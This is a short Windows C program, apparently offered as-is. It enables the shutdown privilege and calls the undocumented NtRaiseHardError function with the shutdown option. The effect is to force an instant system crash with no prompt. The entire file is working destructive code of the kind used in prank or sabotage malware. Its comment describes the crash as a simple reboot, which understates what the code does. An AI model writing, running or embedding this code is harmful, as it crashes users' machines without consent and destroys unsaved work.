#include <windows.h>
#include <winternl.h>
#include <stdio.h>

// Define necessary types for NtRaiseHardError
typedef NTSTATUS(NTAPI *pNtRaiseHardError)(
    NTSTATUS ErrorStatus,
    ULONG NumberOfParameters,
    ULONG UnicodeStringParameterMask,
    PULONG_PTR Parameters,
    ULONG ValidResponseOption,
    PULONG Response
);

typedef NTSTATUS(NTAPI *pRtlAdjustPrivilege)(
    ULONG Privilege,
    BOOLEAN Enable,
    BOOLEAN CurrentThread,
    PBOOLEAN Enabled
);

int main() {
    // 1. Get NtRaiseHardError and RtlAdjustPrivilege from ntdll
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    pNtRaiseHardError NtRaiseHardError = (pNtRaiseHardError)GetProcAddress(hNtdll, "NtRaiseHardError");
    pRtlAdjustPrivilege RtlAdjustPrivilege = (pRtlAdjustPrivilege)GetProcAddress(hNtdll, "RtlAdjustPrivilege");

    // 2. Elevate privileges to enable system shutdown
    BOOLEAN enabled;
    RtlAdjustPrivilege(19, TRUE, FALSE, &enabled); // SeShutdownPrivilege

    // 3. Raise Hard Error (0xC0000022 = STATUS_ACCESS_DENIED, etc.)
    ULONG response;
    // Parameters: ErrorStatus, NumberOfParameters, UnicodeStringParameterMask, Parameters, ValidResponseOption, Response
    // Option 6 (OptionShutdownSystem) causes immediate reboot without dialog
    NtRaiseHardError(0xC0000022, 0, 0, NULL, 6, &response); 

    return 0;
}
